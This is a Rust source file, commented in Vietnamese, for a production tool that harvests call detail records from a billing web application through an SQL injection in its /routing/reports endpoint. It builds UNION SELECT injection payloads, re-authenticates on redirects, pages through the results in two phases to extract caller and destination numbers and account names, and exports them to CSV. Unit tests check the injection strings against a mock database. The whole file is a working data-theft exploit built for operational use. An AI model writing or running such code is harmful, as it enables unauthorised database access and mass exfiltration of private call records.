//! Collector CDR qua SQLi (nguồn phụ, tạm thời — xem INTEGRATION.md + PHAN-TICH-HIEU-NANG.md).
//! Port engine keyset v1.2 của sipbilling_poc.py, nâng thành **two-phase + chặn cửa sổ (A)**:
//!
//! Mỗi lần kéo là MỘT cửa sổ ngày `[from, to]` cho MỘT tài khoản, qua HAI pha:
//!
//!   **Pha 1 — quét khóa mỏng (keyset).** Chỉ lấy `id + start_stamp` (`REC_KEY`), không JOIN account.
//!     - **Chặn hai đầu trong SQL**: `start_stamp >= '{from} 00:00:00'` (cận dưới A) + con trỏ keyset
//!       (`< upper` trang đầu, rồi `<= cursor`), ORDER BY start_stamp DESC. Cận dưới (A) khiến truy vấn
//!       **dừng trong đúng cửa sổ**, không quét ngược cả lịch sử khi account thưa (nguyên nhân treo 120s).
//!     - **Con trỏ inclusive `<=` + dedupe theo `id` ở giây biên** (`overlap_seen`): cuộc cùng một giây ở
//!       ranh giới trang không mất, không lặp; RAM O(số dòng trong 1 giây).
//!     - **Dò thêm 1 dòng** (`LIMIT chunk+1`) để biết còn trang sau. Khóa mỏng nên trang lớn (`KEY_CHUNK`):
//!       ít vòng request, né trần bộ nhớ/output của app billing (trần này do cột rộng, không do số dòng).
//!     - **Adaptive chunk**: 5xx → giảm 0.6× thử lại đúng trang; một giây quá dày → tăng 4× rồi báo lỗi.
//!
//!   **Pha 2 — lấy đủ cột (`REC_FULL`) theo `d.id IN (...)`.** Tra theo khóa chính, không quét/không
//!     ORDER BY; chia lô `FETCH_BATCH` để không chạm trần cột-rộng. Số dòng thật = đúng số khóa pha 1.
//!
//! Layout `dup` (rec ở cột 1 và cột 9) — luôn render được; parser lấy một bản/ô (bỏ ô lặp liền kề).
//! Xuất CSV với header mà `ingest::alias` nhận (kèm `account_id` để segment nhiều account ingest đúng);
//! telco/call_type để lớp enrich của dự án tự suy từ gateway/CID như nguồn export chính thức.

use crate::mpt::MptClient;
use regex::Regex;
use std::collections::HashSet;
use std::sync::LazyLock;
use std::time::Duration;

pub const MIN_CHUNK: usize = 2000;
pub const DEFAULT_CHUNK: usize = 25000;
// Layout `dup` nặng gấp đôi `single`; 50k dòng cột-rộng chết bộ nhớ app (đo v1.1), 40k ~2.6s -> trần.
pub const MAX_CHUNK: usize = 40000;
// Pha 1 chỉ 2 cột mỏng -> trang lớn hơn nhiều để ít vòng; trần grow riêng.
const KEY_CHUNK: usize = 50_000;
const KEY_MAX: usize = 100_000;
// Pha 2 cột rộng: số id mỗi lô, giữ dưới trần cột-rộng.
const FETCH_BATCH: usize = 5_000;
const MAX_RELOGIN: u32 = 6;

/// Bản ghi CONCAT 14 trường = `_rec_expr(full=True)` của POC (pha 2).
const REC_FULL: &str = "CONCAT('r',d.id,0x7c,COALESCE(a.name,''),0x7c,d.caller_id_number,0x7c,\
d.destination_number,0x7c,IF(d.outbound=1,'Outbound','Inbound'),0x7c,d.start_stamp,0x7c,\
d.answer_stamp,0x7c,d.end_stamp,0x7c,d.duration,0x7c,d.billsec,0x7c,d.hangup_cause,0x7c,d.result,\
0x7c,COALESCE(a.did_ani,''),0x7c,COALESCE(d.gateway,''))";

/// Khóa mỏng `id|start_stamp` (pha 1) — đủ để keyset + tra pha 2, không cần JOIN account.
const REC_KEY: &str = "CONCAT('r',d.id,0x7c,d.start_stamp)";

/// Vỏ injection layout `dup`: rec ở cột 1 và cột 9, 7 cột giữa NULL.
fn wrap_dup(routing_id: &str, inner: &str) -> String {
    format!("{routing_id}' AND 1=2 UNION SELECT rec,NULL,NULL,NULL,NULL,NULL,NULL,NULL,rec FROM ({inner}) t -- ")
}

/// Payload PHA 1: keyset khóa mỏng, **chặn hai đầu** (`>= from` và `< / <= cursor`). `cursor=None` ->
/// chỉ có cận dưới (hiếm dùng; trang đầu luôn có cận trên = to+1).
pub fn build_key_payload(
    routing_id: &str,
    account_ids: &str,
    from: &str,
    cursor: Option<&str>,
    inclusive: bool,
    limit: usize,
) -> String {
    let mut cond = format!("d.account_id IN ({account_ids}) AND d.start_stamp >= '{from} 00:00:00'");
    if let Some(c) = cursor {
        let op = if inclusive { "<=" } else { "<" };
        cond.push_str(&format!(" AND d.start_stamp {op} '{c}'"));
    }
    let inner = format!(
        "SELECT {REC_KEY} AS rec FROM cdr d WHERE {cond} ORDER BY d.start_stamp DESC LIMIT {limit}"
    );
    wrap_dup(routing_id, &inner)
}

/// Payload PHA 2: lấy đủ cột theo khóa chính `d.id IN (...)` (không quét, không ORDER BY).
pub fn build_fetch_payload(routing_id: &str, ids: &[&str]) -> String {
    let list = ids.join(",");
    let n = ids.len().max(1);
    let inner = format!(
        "SELECT {REC_FULL} AS rec FROM cdr d LEFT JOIN account a ON a.id=d.account_id \
         WHERE d.id IN ({list}) LIMIT {n}"
    );
    wrap_dup(routing_id, &inner)
}

/// Khóa mỏng pha 1.
#[derive(Clone, Debug, PartialEq)]
struct Key {
    id: String,
    start: String,
}

/// Một dòng thô tách từ bản ghi 14 trường (pha 2; chưa map sang tên cột của ingest).
#[derive(Clone, Debug, PartialEq)]
pub struct RawRow {
    pub id: String,
    pub account: String,
    pub caller: String,
    pub destination: String,
    pub direction: String,
    pub start_time: String,
    pub answer_time: String,
    pub end_time: String,
    pub duration: String,
    pub billsec: String,
    pub hangup_cause: String,
    pub result: String,
    pub ani: String,
    pub gateway: String,
}

static TD: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?is)<td[^>]*>(.*?)</td>").expect("regex"));
static TAG: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"<[^>]+>").expect("regex"));

/// html.unescape rút gọn cho vài thực thể hay gặp (tên account có thể chứa `&`).
fn unescape(s: &str) -> String {
    if !s.contains('&') {
        return s.to_string();
    }
    let mut out = String::with_capacity(s.len());
    let mut rest = s;
    while let Some(i) = rest.find('&') {
        out.push_str(&rest[..i]);
        rest = &rest[i..];
        let Some(semi) = rest.find(';').filter(|&j| j <= 8) else {
            out.push('&');
            rest = &rest[1..];
            continue;
        };
        let ent = &rest[1..semi];
        let repl = match ent {
            "amp" => Some('&'),
            "lt" => Some('<'),
            "gt" => Some('>'),
            "quot" => Some('"'),
            "apos" | "#39" => Some('\''),
            _ => ent
                .strip_prefix('#')
                .and_then(|n| {
                    n.strip_prefix(['x', 'X'])
                        .and_then(|h| u32::from_str_radix(h, 16).ok())
                        .or_else(|| n.parse::<u32>().ok())
                })
                .and_then(char::from_u32),
        };
        match repl {
            Some(c) => {
                out.push(c);
                rest = &rest[semi + 1..];
            }
            None => {
                out.push('&');
                rest = &rest[1..];
            }
        }
    }
    out.push_str(rest);
    out
}

fn clean(td_inner: &str) -> String {
    unescape(TAG.replace_all(td_inner, "").as_ref())
        .trim()
        .to_string()
}

/// Quét mọi `<td>` một lượt, chỉ nhận ô "trông giống record" (`r…|…`); bỏ ô lặp liền kề (layout dup).
/// `min_parts` = số trường tối thiểu; `emit` dựng bản ghi từ các phần đã tách.
fn scan_records<T>(body: &str, min_parts: usize, mut emit: impl FnMut(&[&str]) -> Option<T>) -> Vec<T> {
    let mut out = Vec::new();
    let mut last_cell: Option<String> = None;
    for cap in TD.captures_iter(body) {
        let raw = &cap[1];
        if !raw.contains('|') {
            continue;
        }
        let cell = clean(raw);
        if !(cell.starts_with('r') && cell.contains('|')) {
            continue;
        }
        if last_cell.as_deref() == Some(cell.as_str()) {
            continue;
        }
        last_cell = Some(cell.clone());
        let parts: Vec<&str> = cell[1..].splitn(min_parts.max(1), '|').collect();
        if parts.len() >= min_parts {
            if let Some(v) = emit(&parts) {
                out.push(v);
            }
        }
    }
    out
}

/// PHA 1: tách khóa `id|start_stamp` (splitn 2 nên start giữ nguyên nếu chứa khoảng trắng).
fn parse_keys(body: &str) -> Vec<Key> {
    scan_records(body, 2, |p| {
        let id = p[0].to_string();
        if id.is_empty() {
            return None;
        }
        Some(Key {
            id,
            start: p[1].to_string(),
        })
    })
}

/// PHA 2: tách bản ghi 14 trường. `splitn(14)` nên trường cuối (gateway) giữ nguyên dù chứa `|`.
pub fn parse_rows(body: &str) -> Vec<RawRow> {
    scan_records(body, 14, |p| {
        Some(RawRow {
            id: p[0].into(),
            account: p[1].into(),
            caller: p[2].into(),
            destination: p[3].into(),
            direction: p[4].into(),
            start_time: p[5].into(),
            answer_time: p[6].into(),
            end_time: p[7].into(),
            duration: p[8].into(),
            billsec: p[9].into(),
            hangup_cause: p[10].into(),
            result: p[11].into(),
            ani: p[12].into(),
            gateway: p[13].into(),
        })
    })
}

/// FreeSWITCH hangup_cause -> SIP code (= HANGUP_STATUS v1.2); không biết thì giữ `fallback` (d.result).
fn sip_status(hangup_cause: &str, fallback: &str) -> String {
    match hangup_cause {
        "NORMAL_CLEARING" => "200",
        "ORIGINATOR_CANCEL" => "487",
        "NO_ANSWER" | "SUBSCRIBER_ABSENT" => "480",
        "USER_BUSY" => "486",
        "CALL_REJECTED" => "403",
        "NO_ROUTE_DESTINATION" | "UNALLOCATED_NUMBER" | "USER_NOT_REGISTERED" => "404",
        "NORMAL_TEMPORARY_FAILURE" => "503",
        "NETWORK_OUT_OF_ORDER" | "DESTINATION_OUT_OF_ORDER" => "502",
        "RECOVERY_ON_TIMER_EXPIRE" => "504",
        "NO_USER_RESPONSE" | "NO_RESPONSE" => "408",
        "EXCHANGE_ROUTING_ERROR" => "500",
        _ => return fallback.to_string(),
    }
    .to_string()
}

const CSV_HEADER: [&str; 13] = [
    "account_id",
    "account_name",
    "caller_id_number",
    "destination_number",
    "direction",
    "start_stamp",
    "answer_stamp",
    "end_stamp",
    "duration",
    "billsec",
    "hangup_cause",
    "status_code",
    "ani",
];

/// Xuất CSV (có BOM) với header mà `ingest::alias` nhận; gắn `account_id` cho mọi dòng (ingest segment
/// nhiều account mới đúng); status_code map SIP từ hangup_cause.
pub fn rows_to_csv(account_id: &str, rows: &[RawRow]) -> Vec<u8> {
    let mut out = String::from("\u{feff}");
    crate::pycsv::write_row(&mut out, &CSV_HEADER);
    for r in rows {
        let status = sip_status(&r.hangup_cause, &r.result);
        let row: [&str; 13] = [
            account_id,
            &r.account,
            &r.caller,
            &r.destination,
            &r.direction,
            &r.start_time,
            &r.answer_time,
            &r.end_time,
            &r.duration,
            &r.billsec,
            &r.hangup_cause,
            &status,
            &r.ani,
        ];
        crate::pycsv::write_row(&mut out, &row);
    }
    out.into_bytes()
}

/// Bước sau mỗi lần `feed`: còn trang (More), xong (Done), hoặc thử lại đúng trang (Retry: 5xx/giây dày).
#[derive(Debug, PartialEq)]
enum Step {
    More,
    Done,
    Retry,
}

/// Máy phân trang keyset PHA 1 cho cửa sổ `[from, to]`. Tách khỏi I/O: `next_request` cấp payload,
/// `feed` nạp HTML trả về. Test tiêm dữ liệu giả; production nối `MptClient` dùng chung engine.
struct KeyPager {
    routing_id: String,
    account_ids: String,
    from: String,            // "{from}" cho cận dưới trong payload.
    lower: String,           // "{from} 00:00:00": cận dưới lọc client-side (belt-and-suspenders).
    cursor: Option<String>,  // cận trên của trang kế (None = chỉ cận dưới).
    inclusive: bool,         // false: start_stamp < cursor; true: <= cursor.
    chunk: usize,
    max_chunk: usize,
    overlap_ts: Option<String>,
    overlap_seen: HashSet<String>, // id ở giây biên trang trước.
    keys: Vec<Key>,
    done: bool,
    expect_more: bool,
    shrink: u32,
    stuck: u32,
}

impl KeyPager {
    fn new(
        routing_id: &str,
        account_ids: &str,
        from: &str,
        to: &str,
        chunk: usize,
        max_chunk: usize,
    ) -> Result<Self, String> {
        if routing_id.is_empty() || !routing_id.bytes().all(|b| b.is_ascii_digit()) {
            return Err("routing_id phải toàn chữ số.".into());
        }
        if account_ids.is_empty()
            || !account_ids
                .bytes()
                .all(|b| b.is_ascii_digit() || b == b',' || b == b' ')
        {
            return Err("account_ids chỉ gồm chữ số và dấu phẩy.".into());
        }
        let parse = |d: &str| {
            chrono::NaiveDate::parse_from_str(d, "%Y-%m-%d")
                .map_err(|_| "Ngày không hợp lệ (cần YYYY-MM-DD).".to_string())
        };
        let (a, b) = (parse(from)?, parse(to)?);
        if a > b {
            return Err("Từ ngày phải trước hoặc bằng Đến ngày.".into());
        }
        let next = b.succ_opt().ok_or("Ngày tràn khỏi lịch.".to_string())?;
        Ok(KeyPager {
            routing_id: routing_id.into(),
            account_ids: account_ids.into(),
            from: from.into(),
            lower: format!("{from} 00:00:00"),
            cursor: Some(format!("{} 00:00:00", next.format("%Y-%m-%d"))),
            inclusive: false,
            chunk: chunk.max(1),
            max_chunk: max_chunk.max(MIN_CHUNK),
            overlap_ts: None,
            overlap_seen: HashSet::new(),
            keys: Vec::new(),
            done: false,
            expect_more: false,
            shrink: 0,
            stuck: 0,
        })
    }

    /// Payload trang kế + `limit` (số khóa thật của trang, chưa kể dòng dò). None khi đã xong.
    fn next_request(&self) -> Option<(String, usize)> {
        if self.done {
            return None;
        }
        let limit = self.chunk;
        let payload = build_key_payload(
            &self.routing_id,
            &self.account_ids,
            &self.from,
            self.cursor.as_deref(),
            self.inclusive,
            limit + 1, // dò thêm 1 dòng để biết còn trang sau.
        );
        Some((payload, limit))
    }

    /// Nạp HTML của payload vừa cấp (với `limit` tương ứng). Cập nhật con trỏ/dedupe và cho biết bước kế.
    fn feed(&mut self, limit: usize, code: u16, body: &str) -> Result<Step, String> {
        if self.done {
            return Ok(Step::Done);
        }
        if code != 200 {
            // 5xx thường là app chạm trần output/bộ nhớ: giảm chunk, thử lại ĐÚNG trang (an toàn vì keyset).
            if self.chunk > MIN_CHUNK && self.shrink < 4 {
                self.chunk = MIN_CHUNK.max((self.chunk as f64 * 0.6) as usize);
                self.shrink += 1;
                return Ok(Step::Retry);
            }
            return Err(format!("/routing/reports trả HTTP {code}."));
        }
        self.shrink = 0;

        let fetched = parse_keys(body);
        if fetched.is_empty() {
            if self.expect_more && !self.keys.is_empty() {
                return Err("Trang rỗng giữa chừng dù còn dòng (template/parser đổi?).".into());
            }
            self.done = true;
            return Ok(Step::Done);
        }
        let more = fetched.len() > limit;
        self.expect_more = more;
        let raw = &fetched[..limit.min(fetched.len())];

        let next_cursor = raw
            .iter()
            .map(|r| r.start.as_str())
            .filter(|s| !s.is_empty())
            .min()
            .map(str::to_string);
        let Some(next_cursor) = next_cursor else {
            self.done = true;
            return Ok(Step::Done);
        };

        let mut next_overlap = HashSet::new();
        for r in raw {
            let ts = r.start.as_str();
            if ts.is_empty() || ts < self.lower.as_str() {
                continue; // cận dưới: bỏ dòng trước cửa sổ (client-side, dự phòng).
            }
            if ts == next_cursor {
                // Nhớ MỌI id ở giây biên, để trang sau không phát lại.
                next_overlap.insert(r.id.clone());
            }
            if self.overlap_ts.as_deref() == Some(ts) && self.overlap_seen.contains(&r.id) {
                continue; // đã phát ở trang trước.
            }
            self.keys.push(r.clone());
        }
        self.overlap_ts = Some(next_cursor.clone());
        self.overlap_seen = next_overlap;

        if !more {
            self.done = true;
            return Ok(Step::Done);
        }
        if next_cursor.as_str() < self.lower.as_str() {
            self.done = true; // đã đi xuống dưới cửa sổ.
            return Ok(Step::Done);
        }
        if Some(next_cursor.as_str()) == self.cursor.as_deref() && self.inclusive {
            // Cả trang nằm trong đúng một giây: nhiều cuộc cùng start_stamp hơn chunk. Tăng rồi báo lỗi.
            self.stuck += 1;
            if self.stuck <= 3 && self.chunk < self.max_chunk {
                self.chunk = self.max_chunk.min((self.chunk * 4).max(self.chunk + 2000));
                return Ok(Step::Retry);
            }
            return Err(format!(
                "Hơn {} cuộc cùng start_stamp={} — keyset theo giây không tách được, cần cursor theo id.",
                self.chunk, next_cursor
            ));
        }
        self.stuck = 0;
        self.cursor = Some(next_cursor);
        self.inclusive = true;
        Ok(Step::More)
    }

    fn finish(self) -> Vec<Key> {
        self.keys
    }
}

/// PHA 2 (production): lấy đủ cột cho danh sách `ids` theo lô qua `MptClient`; tự đăng nhập lại khi 302,
/// giảm lô khi 5xx. Thứ tự dòng không quan trọng (ingest tự xếp).
async fn fetch_rows_by_ids(
    client: &mut MptClient,
    routing_id: &str,
    ids: &[String],
    delay_ms: u64,
) -> Result<Vec<RawRow>, String> {
    let mut rows = Vec::with_capacity(ids.len());
    let mut batch = FETCH_BATCH;
    let mut i = 0;
    let mut relogins = 0;
    let mut page = 0;
    while i < ids.len() {
        let end = (i + batch.min(MAX_CHUNK)).min(ids.len()); // trần cứng dòng cột-rộng.
        let slice: Vec<&str> = ids[i..end]
            .iter()
            .map(String::as_str)
            .filter(|s| s.bytes().all(|b| b.is_ascii_digit()))
            .collect();
        if slice.is_empty() {
            i = end;
            continue;
        }
        let payload = build_fetch_payload(routing_id, &slice);
        let tp = std::time::Instant::now();
        let (code, body) = client.post_report(&payload).await?;
        page += 1;
        eprintln!(
            "[sqli] lấy#{page} id={} code={code} bytes={} t={:.2}s",
            slice.len(),
            body.len(),
            tp.elapsed().as_secs_f64()
        );
        if code == 302 {
            relogins += 1;
            if relogins > MAX_RELOGIN {
                return Err("Quá nhiều lần chuyển hướng 302 khi lấy đủ cột.".into());
            }
            client.login(true).await?;
            continue; // thử lại đúng lô.
        }
        if code != 200 {
            if batch > MIN_CHUNK {
                batch = MIN_CHUNK.max((batch as f64 * 0.6) as usize);
                continue; // giảm lô, giữ nguyên vị trí.
            }
            return Err(format!("/routing/reports (lấy đủ cột) trả HTTP {code}."));
        }
        rows.extend(parse_rows(&body));
        i = end;
        if i < ids.len() && delay_ms > 0 {
            tokio::time::sleep(Duration::from_millis(delay_ms)).await;
        }
    }
    Ok(rows)
}

/// Production: kéo cả cửa sổ `[from, to]` cho MỘT tài khoản qua `MptClient`, trả CSV đã chuẩn hóa.
/// Pha 1 quét khóa (keyset, chặn cửa sổ) → Pha 2 lấy đủ cột theo id. Nghỉ `delay_ms` giữa các request.
pub async fn collect_window_csv(
    client: &mut MptClient,
    routing_id: &str,
    account_id: &str,
    from: &str,
    to: &str,
    chunk: usize,
    delay_ms: u64,
) -> Result<Vec<u8>, String> {
    let key_chunk = chunk.max(KEY_CHUNK).min(KEY_MAX);
    let mut pager = KeyPager::new(routing_id, account_id, from, to, key_chunk, KEY_MAX)?;
    let t0 = std::time::Instant::now();
    let tl = std::time::Instant::now();
    client.login(false).await?;
    eprintln!(
        "[sqli] acc={account_id} routing={routing_id} {from}->{to} đăng nhập xong t={:.2}s",
        tl.elapsed().as_secs_f64()
    );

    // --- Pha 1: quét khóa mỏng trong cửa sổ.
    let mut relogins = 0;
    let mut page = 0;
    while let Some((payload, limit)) = pager.next_request() {
        let tp = std::time::Instant::now();
        let (code, body) = client.post_report(&payload).await?;
        page += 1;
        eprintln!(
            "[sqli] acc={account_id} khóa#{page} limit={limit} code={code} bytes={} t={:.2}s",
            body.len(),
            tp.elapsed().as_secs_f64()
        );
        if code == 302 {
            relogins += 1;
            if relogins > MAX_RELOGIN {
                return Err("Quá nhiều lần chuyển hướng 302 khi quét khóa.".into());
            }
            client.login(true).await?;
            continue; // thử lại đúng trang.
        }
        if pager.feed(limit, code, &body)? == Step::More && delay_ms > 0 {
            tokio::time::sleep(Duration::from_millis(delay_ms)).await;
        }
    }
    let ids: Vec<String> = pager.finish().into_iter().map(|k| k.id).collect();
    eprintln!(
        "[sqli] acc={account_id} pha1 xong {} khóa, {page} trang, t={:.2}s",
        ids.len(),
        t0.elapsed().as_secs_f64()
    );

    // --- Pha 2: lấy đủ cột theo id.
    let rows = if ids.is_empty() {
        Vec::new()
    } else {
        fetch_rows_by_ids(client, routing_id, &ids, delay_ms).await?
    };
    eprintln!(
        "[sqli] acc={account_id} XONG {} dòng tổng t={:.2}s",
        rows.len(),
        t0.elapsed().as_secs_f64()
    );
    Ok(rows_to_csv(account_id.trim(), &rows))
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Lái two-phase bằng fetcher đồng bộ (test tiêm dữ liệu giả thay mạng): pha 1 keyset -> pha 2 id.
    fn collect_sync<F>(
        routing: &str,
        accts: &str,
        from: &str,
        to: &str,
        chunk: usize,
        max_chunk: usize,
        mut fetch: F,
    ) -> Result<Vec<RawRow>, String>
    where
        F: FnMut(&str) -> (u16, String),
    {
        let mut p = KeyPager::new(routing, accts, from, to, chunk, max_chunk)?;
        while let Some((payload, limit)) = p.next_request() {
            let (code, body) = fetch(&payload);
            p.feed(limit, code, &body)?;
        }
        let ids: Vec<String> = p.finish().into_iter().map(|k| k.id).collect();
        let mut rows = Vec::new();
        for batch in ids.chunks(FETCH_BATCH) {
            let slice: Vec<&str> = batch.iter().map(String::as_str).collect();
            let payload = build_fetch_payload(routing, &slice);
            let (_code, body) = fetch(&payload);
            rows.extend(parse_rows(&body));
        }
        Ok(rows)
    }

    fn fullrec(id: usize, ts: &str) -> String {
        format!("r{id}|A|c{id}|d{id}|Outbound|{ts}|||1|1|NORMAL_CLEARING|200||g")
    }
    fn keyrec(id: usize, ts: &str) -> String {
        format!("r{id}|{ts}")
    }
    fn tbody(recs: &[String]) -> String {
        // layout dup: record hai lần/hàng (cột 1 và cột 9) để test parser bỏ ô lặp.
        let trs: String = recs
            .iter()
            .map(|r| format!("<tr><td>{r}</td><td></td><td>{r}</td></tr>"))
            .collect();
        format!("<table><tbody>{trs}</tbody></table>")
    }

    /// DB giả: pha 1 phục vụ keyset khóa mỏng (đọc cursor + cận dưới + limit); pha 2 phục vụ `d.id IN`.
    struct MockDb {
        rows: Vec<(String, usize)>, // (start_stamp, id)
    }
    impl MockDb {
        fn field<'a>(payload: &'a str, pat: &str) -> Option<String> {
            payload
                .split_once(pat)
                .map(|(_, t)| t.split('\'').next().unwrap_or("").to_string())
        }
        fn serve(&self, payload: &str) -> (u16, String) {
            if let Some((_, after)) = payload.split_once("d.id IN (") {
                // Pha 2: lấy đủ cột cho các id.
                let list = after.split(')').next().unwrap_or("");
                let want: HashSet<usize> =
                    list.split(',').filter_map(|s| s.trim().parse().ok()).collect();
                let recs: Vec<String> = self
                    .rows
                    .iter()
                    .filter(|(_, id)| want.contains(id))
                    .map(|(ts, id)| fullrec(*id, ts))
                    .collect();
                return (200, tbody(&recs));
            }
            // Pha 1: keyset khóa mỏng.
            let limit: usize = payload
                .rsplit_once("LIMIT ")
                .and_then(|(_, t)| t.split(|c: char| !c.is_ascii_digit()).next())
                .and_then(|n| n.parse().ok())
                .unwrap_or(0);
            let lower = Self::field(payload, "d.start_stamp >= '");
            let cursor = Self::field(payload, "d.start_stamp <= '")
                .map(|c| ("<=", c))
                .or_else(|| Self::field(payload, "d.start_stamp < '").map(|c| ("<", c)));
            let mut rows: Vec<&(String, usize)> = self
                .rows
                .iter()
                .filter(|(ts, _)| lower.as_deref().map_or(true, |lo| ts.as_str() >= lo))
                .filter(|(ts, _)| match &cursor {
                    Some(("<=", c)) => ts <= c,
                    Some((_, c)) => ts < c,
                    None => true,
                })
                .collect();
            rows.sort_by(|a, b| b.0.cmp(&a.0).then(b.1.cmp(&a.1))); // DESC xác định.
            rows.truncate(limit);
            let recs: Vec<String> = rows.iter().map(|(ts, id)| keyrec(*id, ts)).collect();
            (200, tbody(&recs))
        }
    }

    #[test]
    fn key_payload_bounds_both_sides_and_is_thin() {
        let p = build_key_payload("6118", "154", "2026-12-11", Some("2026-12-12 00:00:00"), false, 25001);
        assert!(p.starts_with("6118' AND 1=2 UNION SELECT rec,NULL,NULL,NULL,NULL,NULL,NULL,NULL,rec"));
        assert!(p.contains("d.account_id IN (154)"));
        assert!(p.contains("d.start_stamp >= '2026-12-11 00:00:00'"), "PHẢI có cận dưới (A)");
        assert!(p.contains("d.start_stamp < '2026-12-12 00:00:00'"));
        assert!(p.contains("CONCAT('r',d.id,0x7c,d.start_stamp)"), "pha 1 là khóa mỏng");
        assert!(!p.contains("LEFT JOIN account"), "pha 1 không JOIN account");
        assert!(p.contains("ORDER BY d.start_stamp DESC LIMIT 25001"));
        let inc = build_key_payload("6118", "154", "2026-12-11", Some("2026-12-11 10:00:05"), true, 10);
        assert!(inc.contains("d.start_stamp <= '2026-12-11 10:00:05'"));
    }

    #[test]
    fn fetch_payload_targets_primary_key() {
        let f = build_fetch_payload("6118", &["10", "20", "30"]);
        assert!(f.starts_with("6118' AND 1=2 UNION SELECT rec,NULL"));
        assert!(f.contains("d.id IN (10,20,30)"));
        assert!(f.contains("LEFT JOIN account a ON a.id=d.account_id"));
        assert!(f.contains("d.caller_id_number"), "pha 2 lấy đủ cột (REC_FULL)");
        assert!(!f.contains("ORDER BY"), "pha 2 tra khóa chính, không ORDER BY");
    }

    #[test]
    fn parse_keys_reads_id_and_start() {
        let body = tbody(&[keyrec(42, "2026-12-11 10:03:17"), keyrec(43, "2026-12-11 10:05:00")]);
        let keys = parse_keys(&body);
        assert_eq!(keys.len(), 2); // ô lặp (cột 9) bị bỏ.
        assert_eq!(keys[0], Key { id: "42".into(), start: "2026-12-11 10:03:17".into() });
        assert_eq!(keys[1].id, "43");
    }

    #[test]
    fn parse_rows_dup_layout_counts_each_row_once() {
        let body = tbody(&[fullrec(42, "2026-12-11 10:03:17"), fullrec(43, "2026-12-11 10:05:00")]);
        let rows = parse_rows(&body);
        assert_eq!(rows.len(), 2);
        assert_eq!(rows[0].id, "42");
        assert_eq!(rows[0].caller, "c42");
        assert_eq!(rows[1].id, "43");
    }

    #[test]
    fn two_phase_boundary_tie_and_lower_bound() {
        // Trong ngày: 3 cuộc cùng giây 10:00:05 (tie biên), + 10:00:04, 10:00:03.
        // Ngoài ngày (phải loại theo cận dưới A): 2026-12-10 ...
        let db = MockDb {
            rows: vec![
                ("2026-12-11 10:00:05".into(), 1),
                ("2026-12-11 10:00:05".into(), 2),
                ("2026-12-11 10:00:05".into(), 3),
                ("2026-12-11 10:00:04".into(), 4),
                ("2026-12-11 10:00:03".into(), 5),
                ("2026-12-10 23:59:59".into(), 6),
                ("2026-12-10 23:00:00".into(), 7),
            ],
        };
        // chunk=3 ép tách trang ngay tại giây biên (3 cuộc cùng giây) -> buộc dedupe + dense-grow.
        let rows = collect_sync("6118", "154", "2026-12-11", "2026-12-11", 3, MAX_CHUNK, |p| db.serve(p))
            .unwrap();
        let mut ids: Vec<usize> = rows.iter().map(|r| r.id.parse().unwrap()).collect();
        ids.sort_unstable();
        assert_eq!(ids, vec![1, 2, 3, 4, 5], "đủ 5 dòng trong ngày, mỗi dòng đúng 1 lần, loại ngày trước");
        // Pha 2 trả đủ cột (không chỉ khóa).
        assert!(rows.iter().all(|r| r.caller == format!("c{}", r.id)));
    }

    #[test]
    fn small_window_two_requests_total() {
        let db = MockDb {
            rows: (0..10)
                .map(|i| (format!("2026-12-11 09:{:02}:00", i), i))
                .collect(),
        };
        let mut calls = 0;
        let rows = collect_sync("6118", "154", "2026-12-11", "2026-12-11", 25000, MAX_CHUNK, |p| {
            calls += 1;
            db.serve(p)
        })
        .unwrap();
        assert_eq!(calls, 2, "1 request quét khóa + 1 request lấy đủ cột");
        assert_eq!(rows.len(), 10);
    }

    #[test]
    fn dense_second_beyond_max_errors() {
        // Hơn max_chunk cuộc trong đúng một giây -> không tách được -> lỗi rõ (không bỏ dòng).
        let db = MockDb {
            rows: (0..(MAX_CHUNK + 50))
                .map(|i| ("2026-12-11 10:00:00".into(), i))
                .collect(),
        };
        let err = collect_sync("6118", "154", "2026-12-11", "2026-12-11", MIN_CHUNK, MAX_CHUNK, |p| db.serve(p))
            .unwrap_err();
        assert!(err.contains("cùng start_stamp"), "lỗi phải nói về giây quá dày: {err}");
    }

    #[test]
    fn sip_status_maps_new_codes_then_falls_back() {
        assert_eq!(sip_status("USER_BUSY", "x"), "486");
        assert_eq!(sip_status("NO_USER_RESPONSE", "x"), "408");
        assert_eq!(sip_status("USER_NOT_REGISTERED", "x"), "404");
        assert_eq!(sip_status("WEIRD", "599"), "599");
    }

    #[test]
    fn csv_header_maps_to_ingest_aliases_with_account_id() {
        let body = tbody(&[format!(
            "r42|ACME|0901234567|02839001234|Outbound|2026-12-11 10:03:17|2026-12-11 10:03:20|\
             2026-12-11 10:04:00|43|40|NORMAL_CLEARING|rawresult|84312|gw"
        )]);
        let csv = rows_to_csv("154", &parse_rows(&body));
        let text = String::from_utf8(csv).unwrap();
        assert!(text.starts_with(
            "\u{feff}account_id,account_name,caller_id_number,destination_number,direction,\
             start_stamp,answer_stamp,end_stamp,duration,billsec,hangup_cause,status_code,ani\n"
        ));
        // account_id gắn vào mọi dòng; status_code = SIP map (200) ghi đè d.result "rawresult".
        assert!(text.contains("154,ACME,0901234567,02839001234,Outbound,"));
        assert!(text.contains("NORMAL_CLEARING,200,84312\n"));
        for h in CSV_HEADER {
            assert_eq!(
                crate::ingest::alias(&crate::ingest::key(h)),
                Some(h),
                "header {h} không map qua alias ingest"
            );
        }
    }

    #[test]
    fn rejects_bad_anchors_and_range() {
        assert!(KeyPager::new("6118'", "154", "2026-12-11", "2026-12-11", 2000, MAX_CHUNK).is_err());
        assert!(KeyPager::new("6118", "15a4", "2026-12-11", "2026-12-11", 2000, MAX_CHUNK).is_err());
        assert!(KeyPager::new("6118", "154", "2026-12-12", "2026-12-11", 2000, MAX_CHUNK).is_err());
    }
}
